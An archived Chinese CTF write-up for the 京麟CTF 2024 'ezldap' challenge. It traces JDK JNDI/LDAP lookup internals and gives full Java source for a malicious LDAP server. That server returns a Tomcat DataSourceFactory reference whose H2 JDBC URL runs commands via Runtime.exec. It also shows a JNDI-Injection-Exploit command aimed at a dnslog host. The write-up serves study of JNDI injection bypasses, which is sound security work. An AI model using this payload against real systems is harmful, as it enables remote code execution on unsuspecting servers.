---
title: 京麟CTF 2024 ezldap
author: John Doe
blog_name: ycxlo's Blog
blog_url: https://ilikeoyt.github.io/
source_url: https://ilikeoyt.github.io/2024/06/19/%E4%BA%AC%E9%BA%9FCTF-2024-ezldap
published_at: '2024-06-19'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: 题目总览考察在truestSerialData关闭的场景下通过jndi:ldap协议打本地工厂类的绕过 题目环境是其他师傅自己写出来的，题目本身无附件，只能通过heapdump进行相关的分析，在actuator/env中设置truestSerialData为false
  然后依赖中是有tomcat-jdbc-9.0.83...
license: 版权归原作者所有
content_hash: sha256:970e4661e081d9d5aeb99e5b2975b7408d0282159fe04f9dce3c20b7446aef0f
---

> **原文标题**：京麟CTF 2024 ezldap
> **作者 / 博客**：John Doe（[ycxlo's Blog](https://ilikeoyt.github.io/)）
> **原文链接**：<https://ilikeoyt.github.io/2024/06/19/%E4%BA%AC%E9%BA%9FCTF-2024-ezldap>
> **发布日期**：2024-06-19 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 题目总览

考察在`truestSerialData`关闭的场景下通过`jndi:ldap`协议打本地工厂类的绕过

题目环境是其他师傅自己写出来的，题目本身无附件，只能通过heapdump进行相关的分析，在actuator/env中设置truestSerialData为false

然后依赖中是有tomcat-jdbc-9.0.83.jar以及h2-2.1.214.jar两个依赖

## 调试分析

编写一个Test文件用于调试

```
import javax.naming.InitialContext;

public class Test {
    public static void main(String[] args) throws Exception {
        System.setProperty("com.sun.jndi.ldap.object.trustSerialData", "false");
        InitialContext initialContext = new InitialContext();
        String path  = "localhost:1389/deserialURLDNS";
        String url = "ldap://" + path;
        initialContext.lookup(url);
    }
}
```

然后开一个ldap-server，开始调试

```
java -jar JNDI-Injection-Exploit-Plus-2.4-SNAPSHOT-all.jar -C http://vpnbes.dnslog.cn -A 127.0.0.1
```

![image-20240619172401924](https://ilikeoyt.github.io/image/image-20240619172401924.png)

前面就是层层调用各种类的lookup，解析我们的ldap协议，我们跟进到LdapCtx的c_lookeup方法

![image-20240619172710672](https://ilikeoyt.github.io/image/image-20240619172710672.png)

随后会调用doSearchOnce方法获取ldap-server的信息

![image-20240619175533468](https://ilikeoyt.github.io/image/image-20240619175533468.png)

其中javaserializeddata就是我们ldap-server插入的反序列化数据，然后会将这个数据存入到attrs中

![image-20240619175904310](https://ilikeoyt.github.io/image/image-20240619175904310.png)

然后判断attrs中JavaClassName是否为null

![image-20240619180117944](https://ilikeoyt.github.io/image/image-20240619180117944.png)

也就是只要请求了ldap的javaclassname，就会步入到Obj.decodeObject方法，跟进

![image-20240619180743244](https://ilikeoyt.github.io/image/image-20240619180743244.png)

首先获取codebase，也就是看是否有需要远程加载类的路径，然后获取serializedata，如果检验通过的话，便会调用deserializeObject方法对其进行反序列化，那我们到底能不能过if能，答案是不行的

![image-20240619181201618](https://ilikeoyt.github.io/image/image-20240619181201618.png)

虽然jdk17中，trustSerialData默认为true

![image-20240619193209564](https://ilikeoyt.github.io/image/image-20240619193209564.png)

但由于我们在代码中设置了它为false，随后便会抛出异常

所以这条路走不通，我们继续往下看看decodeObject方法

![image-20240619193725951](https://ilikeoyt.github.io/image/image-20240619193725951.png)

如果JAVA_ATTRIBUTES[REMOTE_LOC]不为null的话，就会调用decodeRmiObject方法（JAVA_ATTRIBUTES[REMOTE_LOC]为javaRemoteLocation）

我们看一下这个方法

![image-20240619193924336](https://ilikeoyt.github.io/image/image-20240619193924336.png)

返回了一个reference类，而这个方法只给`Reference`塞进去`javaClassName`，`javaRemoteLocation`。我们的目的是打本地工厂类，最起码需要塞进去`javaFactory`这个属性

![image-20240619194954754](https://ilikeoyt.github.io/image/image-20240619194954754.png)

所以这里也走不通

再继续看

![image-20240619195101889](https://ilikeoyt.github.io/image/image-20240619195101889.png)

如果attr中包含了JAVA_OBJECT_CLASSES[REF_OBJECT]，也就是javaNamingReference的话，那么就会调用decodeReference方法

那我们调整一下ldap-server的处理逻辑

![image-20240619210946438](https://ilikeoyt.github.io/image/image-20240619210946438.png)

再进行调试，成功步入到decodeReference方法中

![image-20240619211105395](https://ilikeoyt.github.io/image/image-20240619211105395.png)

会实例化这样一个Reference对象

![image-20240619211403681](https://ilikeoyt.github.io/image/image-20240619211403681.png)

最后会将这个对象返回

![image-20240619211725762](https://ilikeoyt.github.io/image/image-20240619211725762.png)

然后回到c_lookup方法，会调用到DirectoryManager.getObjectInstance方法

![image-20240619211824265](https://ilikeoyt.github.io/image/image-20240619211824265.png)

接着便会实例化factory对象

![image-20240619211942262](https://ilikeoyt.github.io/image/image-20240619211942262.png)

然后调用createDataSource方法，触发JDBC连接

![image-20240619212045000](https://ilikeoyt.github.io/image/image-20240619212045000.png)

而现在properties还是空的，properties又是从ref中取出的

![image-20240619212256265](https://ilikeoyt.github.io/image/image-20240619212256265.png)

所以我们重新再看一下decodeReference方法

有这样一段if语句，用于处理refaddress

![image-20240619212549534](https://ilikeoyt.github.io/image/image-20240619212549534.png)

我们看一下最后的代码

![image-20240619212613627](https://ilikeoyt.github.io/image/image-20240619212613627.png)

就是将refAddrList中的元素复制到ref中

回过头继续看if

![image-20240619213349807](https://ilikeoyt.github.io/image/image-20240619213349807.png)

这里会对取出的attr进行一个遍历，也就是javaReferenceAddress的值

然后取第一个字符为分隔符

![image-20240619213527921](https://ilikeoyt.github.io/image/image-20240619213527921.png)

然后posnStr就是第一个和第二个分隔符之间的字符

![image-20240619213638510](https://ilikeoyt.github.io/image/image-20240619213638510.png)

然后取type，就是最后exp中的url

最后通过setElementAt设置索引，赋值给refAddrList

![image-20240619213824144](https://ilikeoyt.github.io/image/image-20240619213824144.png)

后面就是打`h2jdbc`了，`java15`之后没有`nashorn`，所以通过`javac`执行代码。

## 复现

ldap-server

```
import com.unboundid.ldap.listener.InMemoryDirectoryServer;
import com.unboundid.ldap.listener.InMemoryDirectoryServerConfig;
import com.unboundid.ldap.listener.InMemoryListenerConfig;
import com.unboundid.ldap.listener.interceptor.InMemoryInterceptedSearchResult;
import com.unboundid.ldap.listener.interceptor.InMemoryOperationInterceptor;
import com.unboundid.ldap.sdk.Entry;
import com.unboundid.ldap.sdk.LDAPResult;
import com.unboundid.ldap.sdk.ResultCode;

import javax.naming.Reference;
import javax.naming.StringRefAddr;
import javax.net.ServerSocketFactory;
import javax.net.SocketFactory;
import javax.net.ssl.SSLSocketFactory;
import java.net.InetAddress;
import java.util.Properties;

public class exp {
    public static void main(String[] args) {
        try {
            InMemoryDirectoryServerConfig config = new InMemoryDirectoryServerConfig("dc=example,dc=com");
            config.setListenerConfigs(new InMemoryListenerConfig(
                    "listen",
                    InetAddress.getByName("0.0.0.0"),
                    1389,
                    ServerSocketFactory.getDefault(),
                    SocketFactory.getDefault(),
                    (SSLSocketFactory) SSLSocketFactory.getDefault()));

            config.addInMemoryOperationInterceptor(new OperationInterceptor());
            InMemoryDirectoryServer ds = new InMemoryDirectoryServer(config);
            System.out.println("[LDAP] Listening on 0.0.0.0:1389");
            ds.startListening();
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
    public static class OperationInterceptor extends InMemoryOperationInterceptor {

        @Override
        public void processSearchResult(InMemoryInterceptedSearchResult searchResult) {
            String base = searchResult.getRequest().getBaseDN();
            Entry e = new Entry(base);
            e.addAttribute("objectClass","javaNamingReference");

            e.addAttribute("javaClassName", "javax.sql.DataSource");
            e.addAttribute("javaFactory","org.apache.tomcat.jdbc.pool.DataSourceFactory");
            String JDBC_URL = "jdbc:h2:mem:testdb;TRACE_LEVEL_SYSTEM_OUT=3;INIT=CREATE ALIAS EXEC AS 'String shellexec(String cmd) throws java.io.IOException {Runtime.getRuntime().exec(cmd)\\;return \"1\"\\;}'\\;CALL EXEC ('calc')";
            e.addAttribute("javaReferenceAddress",new String[]{"/0/url/"+JDBC_URL,"/1/driverClassName/org.h2.Driver","/2/username/ycxlo","/3/password/ycxlo","/4/initialSize/1"});

            try {
                searchResult.sendSearchEntry(e);
                searchResult.setResult(new LDAPResult(0, ResultCode.SUCCESS));
            } catch (Exception ex) {
                ex.printStackTrace();
            }
        }
    }
}
```

![image-20240619214219385](https://ilikeoyt.github.io/image/image-20240619214219385.png)

[Polar2024夏季赛-java题目](https://ilikeoyt.github.io/2024/06/04/Polar2024%E5%A4%8F%E5%AD%A3%E8%B5%9B-java%E9%A2%98%E7%9B%AE/)

[Apache InLong < 1.12.0 JDBC反序列化漏洞分析(CVE-2024-26579)](https://ilikeoyt.github.io/2024/06/28/Apache-InLong-1-12-0-JDBC%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90-CVE-2024-26579/)

© 2024 ycxlo

Powered by [Hexo](https://hexo.io/) & [NexT.Muse](https://muse.theme-next.org/)
